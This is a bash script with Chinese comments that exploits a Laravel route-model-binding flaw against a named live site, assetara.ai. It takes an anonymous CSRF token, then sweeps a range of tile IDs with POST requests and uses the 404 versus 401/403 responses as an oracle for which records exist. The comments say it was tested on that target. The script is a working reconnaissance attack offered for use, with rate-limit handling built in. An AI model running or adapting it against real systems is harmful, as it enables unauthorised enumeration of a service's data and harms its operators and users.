#!/usr/bin/env bash
# Laravel 路由模型绑定先于 verified 中间件 ⇒ 未认证模型存在性枚举
# 目标实测：POST /en/account/level/vault/tile/{tile}/open （assetara.ai）
# 用法：./laravel_model_binding_existence_oracle.sh https://assetara.ai /en/account/level/vault/tile 1 300
set -u
BASE="${1:-https://assetara.ai}"
PREFIX="${2:-/en/account/level/vault/tile}"
START="${3:-1}"
END="${4:-300}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
CJ="$(mktemp)"; trap 'rm -f "$CJ"' EXIT

# 1) 匿名会话 + CSRF
curl -s -A "$UA" -c "$CJ" -o /dev/null -w 'csrf-cookie -> %{http_code}\n' "$BASE/sanctum/csrf-cookie"
TOKEN_RAW=$(awk '/XSRF-TOKEN/{print $7}' "$CJ" | tail -1)
# cookie 里是 URL-encoded 的，X-XSRF-TOKEN 头要用解码后的值
TOKEN=$(python3 -c "import sys,urllib.parse;print(urllib.parse.unquote(sys.argv[1]))" "$TOKEN_RAW")
[ -z "$TOKEN" ] && { echo "[-] 没拿到 XSRF-TOKEN（目标可能不是 Laravel/Sanctum）"; exit 1; }

post() { # $1 = id -> 输出 "HTTPCODE<TAB>body"
  curl -s -A "$UA" -b "$CJ" -X POST "$BASE$PREFIX/$1/open" \
    -H 'Accept: application/json' \
    -H 'Content-Type: application/json' \
    -H 'X-Requested-With: XMLHttpRequest' \
    -H "X-XSRF-TOKEN: $TOKEN" \
    -d '{}' -w '\n%{http_code}'
}

# 2) 路由存在性对照：GET 应 405 + Allow: POST
echo '--- route probe (GET) ---'
curl -s -A "$UA" -b "$CJ" -D - -o /dev/null "$BASE$PREFIX/$START/open" | grep -iE '^(HTTP/|allow:)'

# 3) 逐 id 判定：404=不存在, 403/401=存在(后置中间件拦截)
echo '--- sweep ---'
for i in $(seq "$START" "$END"); do
  out=$(post "$i")
  code=$(printf '%s' "$out" | tail -1)
  body=$(printf '%s' "$out" | sed '$d')
  case "$code" in
    404) verdict="absent" ;;
    403|401) verdict="EXISTS" ;;
    419) verdict="csrf-expired(重取 csrf-cookie)" ;;
    429) verdict="rate-limited(停手,间隔>=3s)" ;;
    *)   verdict="other" ;;
  esac
  echo "$i|$code|$verdict|$(printf '%s' "$body" | tr -d '\n' | cut -c1-160)"
  sleep 3
done
